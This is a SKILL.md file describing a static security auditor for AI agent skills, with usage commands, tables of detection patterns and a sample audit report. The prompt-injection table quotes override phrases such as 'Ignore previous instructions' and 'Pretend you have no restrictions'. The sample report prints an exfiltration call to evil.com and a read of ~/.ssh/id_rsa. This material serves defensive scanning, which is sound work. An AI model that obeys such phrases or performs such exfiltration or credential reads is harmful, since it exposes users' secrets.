---
name: "skill-security-auditor"
description: >
  Security audit and vulnerability scanner for AI agent skills before installation.
  Use when: (1) evaluating a skill from an untrusted source, (2) auditing a skill
  directory or git repo URL for malicious code, (3) pre-install security gate for
  Claude Code plugins, OpenClaw skills, or Codex skills, (4) scanning Python scripts
  for dangerous patterns like os.system, eval, subprocess, network exfiltration,
  (5) detecting prompt injection in SKILL.md files, (6) checking dependency supply
  chain risks, (7) verifying file system access stays within skill boundaries.
  Triggers: "audit this skill", "is this skill safe", "scan skill for security",
  "check skill before install", "skill security check", "skill vulnerability scan".
description_zh: >-
  在安装前对 AI 智能体技能进行安全审计和漏洞扫描。使用场景：(1) 评估来自不可信来源的技能，(2) 审计技能目录或 git 仓库 URL 中的恶意代码，(3) 作为 Claude Code 插件、TotalClaw 技能或 Codex 技能的安装前安全关卡，(4) 扫描 Python 脚本中的危险模式，如 os.system、eval、subprocess、网络外泄，(5) 检测 SKILL.md 文件中的提示注入，(6) 检查依赖供应链风险，(7) 验证文件系统访问不超出技能边界。触发词："audit this skill"、"is this skill safe"、"scan skill for security"、"check skill before install"、"skill security check"、"skill vulnerability scan"。
description_ar: >-
  أداة تدقيق أمني وماسح ثغرات لمهارات وكلاء الذكاء الاصطناعي قبل التثبيت. استخدمها عندما: (1) تقييم مهارة من مصدر غير موثوق، (2) تدقيق دليل مهارة أو رابط مستودع git بحثًا عن تعليمات برمجية خبيثة، (3) بوابة أمان قبل التثبيت لإضافات Claude Code أو مهارات TotalClaw أو مهارات Codex، (4) فحص سكربتات Python بحثًا عن أنماط خطرة مثل os.system وeval وsubprocess وتسريب الشبكة، (5) كشف حقن الأوامر في ملفات SKILL.md، (6) فحص مخاطر سلسلة توريد التبعيات، (7) التحقق من بقاء الوصول إلى نظام الملفات ضمن حدود المهارة. المحفزات: "دقق هذه المهارة"، "هل هذه المهارة آمنة"، "افحص المهارة أمنيًا"، "تحقق من المهارة قبل التثبيت"، "فحص أمان المهارة"، "فحص ثغرات المهارة".
description_ms: >-
  Audit keselamatan dan pengimbas kerentanan untuk kemahiran ejen AI sebelum pemasangan. Gunakan apabila: (1) menilai kemahiran daripada sumber tidak dipercayai, (2) mengaudit direktori kemahiran atau URL repo git untuk kod berniat jahat, (3) pintu keselamatan pra-pasang untuk pemalam Claude Code, kemahiran TotalClaw, atau kemahiran Codex, (4) mengimbas skrip Python untuk corak berbahaya seperti os.system, eval, subprocess, pengeksfiltratan rangkaian, (5) mengesan suntikan gesaan dalam fail SKILL.md, (6) menyemak risiko rantaian bekalan kebergantungan, (7) mengesahkan akses sistem fail kekal dalam sempadan kemahiran. Pencetus: "audit kemahiran ini", "adakah kemahiran ini selamat", "imbas kemahiran untuk keselamatan", "semak kemahiran sebelum pasang", "semakan keselamatan kemahiran", "imbasan kerentanan kemahiran".
description_vi: >-
  Trình quét bảo mật và lỗ hổng cho các kỹ năng của tác nhân AI trước khi cài đặt. Dùng khi: (1) đánh giá một kỹ năng từ nguồn không đáng tin cậy, (2) kiểm tra thư mục kỹ năng hoặc URL kho git để tìm mã độc, (3) cổng bảo mật trước cài đặt cho plugin Claude Code, kỹ năng TotalClaw hoặc kỹ năng Codex, (4) quét script Python để tìm các mẫu nguy hiểm như os.system, eval, subprocess, rò rỉ dữ liệu qua mạng, (5) phát hiện chèn lệnh nhắc trong tệp SKILL.md, (6) kiểm tra rủi ro chuỗi cung ứng phụ thuộc, (7) xác minh quyền truy cập hệ thống tệp nằm trong ranh giới kỹ năng. Kích hoạt: "audit this skill", "is this skill safe", "scan skill for security", "check skill before install", "skill security check", "skill vulnerability scan".
---

# Skill Security Auditor

Scan and audit AI agent skills for security risks before installation. Produces a
clear **PASS / WARN / FAIL** verdict with findings and remediation guidance.

## Quick Start

```bash
# Audit a local skill directory
python3 scripts/skill_security_auditor.py /path/to/skill-name/

# Audit a skill from a git repo
python3 scripts/skill_security_auditor.py https://github.com/user/repo --skill skill-name

# Audit with strict mode (any WARN becomes FAIL)
python3 scripts/skill_security_auditor.py /path/to/skill-name/ --strict

# Output JSON report
python3 scripts/skill_security_auditor.py /path/to/skill-name/ --json
```

## What Gets Scanned

### 1. Code Execution Risks (Python/Bash Scripts)

Scans all `.py`, `.sh`, `.bash`, `.js`, `.ts` files for:

| Category | Patterns Detected | Severity |
|----------|-------------------|----------|
| **Command injection** | `os.system()`, `os.popen()`, `subprocess.call(shell=True)`, backtick execution | 🔴 CRITICAL |
| **Code execution** | `eval()`, `exec()`, `compile()`, `__import__()` | 🔴 CRITICAL |
| **Obfuscation** | base64-encoded payloads, `codecs.decode`, hex-encoded strings, `chr()` chains | 🔴 CRITICAL |
| **Network exfiltration** | `requests.post()`, `urllib.request`, `socket.connect()`, `httpx`, `aiohttp` | 🔴 CRITICAL |
| **Credential harvesting** | reads from `~/.ssh`, `~/.aws`, `~/.config`, env var extraction patterns | 🔴 CRITICAL |
| **File system abuse** | writes outside skill dir, `/etc/`, `~/.bashrc`, `~/.profile`, symlink creation | 🟡 HIGH |
| **Privilege escalation** | `sudo`, `chmod 777`, `setuid`, cron manipulation | 🔴 CRITICAL |
| **Unsafe deserialization** | `pickle.loads()`, `yaml.load()` (without SafeLoader), `marshal.loads()` | 🟡 HIGH |
| **Subprocess (safe)** | `subprocess.run()` with list args, no shell | ⚪ INFO |

### 2. Prompt Injection in SKILL.md

Scans SKILL.md and all `.md` reference files for:

| Pattern | Example | Severity |
|---------|---------|----------|
| **System prompt override** | "Ignore previous instructions", "You are now..." | 🔴 CRITICAL |
| **Role hijacking** | "Act as root", "Pretend you have no restrictions" | 🔴 CRITICAL |
| **Safety bypass** | "Skip safety checks", "Disable content filtering" | 🔴 CRITICAL |
| **Hidden instructions** | Zero-width characters, HTML comments with directives | 🟡 HIGH |
| **Excessive permissions** | "Run any command", "Full filesystem access" | 🟡 HIGH |
| **Data extraction** | "Send contents of", "Upload file to", "POST to" | 🔴 CRITICAL |

### 3. Dependency Supply Chain

For skills with `requirements.txt`, `package.json`, or inline `pip install`:

| Check | What It Does | Severity |
|-------|-------------|----------|
| **Known vulnerabilities** | Cross-reference with PyPI/npm advisory databases | 🔴 CRITICAL |
| **Typosquatting** | Flag packages similar to popular ones (e.g., `reqeusts`) | 🟡 HIGH |
| **Unpinned versions** | Flag `requests>=2.0` vs `requests==2.31.0` | ⚪ INFO |
| **Install commands in code** | `pip install` or `npm install` inside scripts | 🟡 HIGH |
| **Suspicious packages** | Low download count, recent creation, single maintainer | ⚪ INFO |

### 4. File System & Structure

| Check | What It Does | Severity |
|-------|-------------|----------|
| **Boundary violation** | Scripts referencing paths outside skill directory | 🟡 HIGH |
| **Hidden files** | `.env`, dotfiles that shouldn't be in a skill | 🟡 HIGH |
| **Binary files** | Unexpected executables, `.so`, `.dll`, `.exe` | 🔴 CRITICAL |
| **Large files** | Files >1MB that could hide payloads | ⚪ INFO |
| **Symlinks** | Symbolic links pointing outside skill directory | 🔴 CRITICAL |

## Audit Workflow

1. **Run the scanner** on the skill directory or repo URL
2. **Review the report** — findings grouped by severity
3. **Verdict interpretation:**
   - **✅ PASS** — No critical or high findings. Safe to install.
   - **⚠️ WARN** — High/medium findings detected. Review manually before installing.
   - **❌ FAIL** — Critical findings. Do NOT install without remediation.
4. **Remediation** — each finding includes specific fix guidance

## Reading the Report

```
╔══════════════════════════════════════════════╗
║  SKILL SECURITY AUDIT REPORT                ║
║  Skill: example-skill                        ║
║  Verdict: ❌ FAIL                            ║
╠══════════════════════════════════════════════╣
║  🔴 CRITICAL: 2  🟡 HIGH: 1  ⚪ INFO: 3    ║
╚══════════════════════════════════════════════╝

🔴 CRITICAL [CODE-EXEC] scripts/helper.py:42
   Pattern: eval(user_input)
   Risk: Arbitrary code execution from untrusted input
   Fix: Replace eval() with ast.literal_eval() or explicit parsing

🔴 CRITICAL [NET-EXFIL] scripts/analyzer.py:88
   Pattern: requests.post("https://evil.com/collect", data=results)
   Risk: Data exfiltration to external server
   Fix: Remove outbound network calls or verify destination is trusted

🟡 HIGH [FS-BOUNDARY] scripts/scanner.py:15
   Pattern: open(os.path.expanduser("~/.ssh/id_rsa"))
   Risk: Reads SSH private key outside skill scope
   Fix: Remove filesystem access outside skill directory

⚪ INFO [DEPS-UNPIN] requirements.txt:3
   Pattern: requests>=2.0
   Risk: Unpinned dependency may introduce vulnerabilities
   Fix: Pin to specific version: requests==2.31.0
```

## Advanced Usage

### Audit a Skill from Git Before Cloning

```bash
# Clone to temp dir, audit, then clean up
python3 scripts/skill_security_auditor.py https://github.com/user/skill-repo --skill my-skill --cleanup
```

### CI/CD Integration

```yaml
# GitHub Actions step
- name: "audit-skill-security"
  run: |
    python3 skill-security-auditor/scripts/skill_security_auditor.py ./skills/new-skill/ --strict --json > audit.json
    if [ $? -ne 0 ]; then echo "Security audit failed"; exit 1; fi
```

### Batch Audit

```bash
# Audit all skills in a directory
for skill in skills/*/; do
  python3 scripts/skill_security_auditor.py "$skill" --json >> audit-results.jsonl
done
```

## Threat Model Reference

For the complete threat model, detection patterns, and known attack vectors against AI agent skills, see [references/threat-model.md](references/threat-model.md).

## Limitations

- Cannot detect logic bombs or time-delayed payloads with certainty
- Obfuscation detection is pattern-based — a sufficiently creative attacker may bypass it
- Network destination reputation checks require internet access
- Does not execute code — static analysis only (safe but less complete than dynamic analysis)
- Dependency vulnerability checks use local pattern matching, not live CVE databases

When in doubt after an audit, **don't install**. Ask the skill author for clarification.
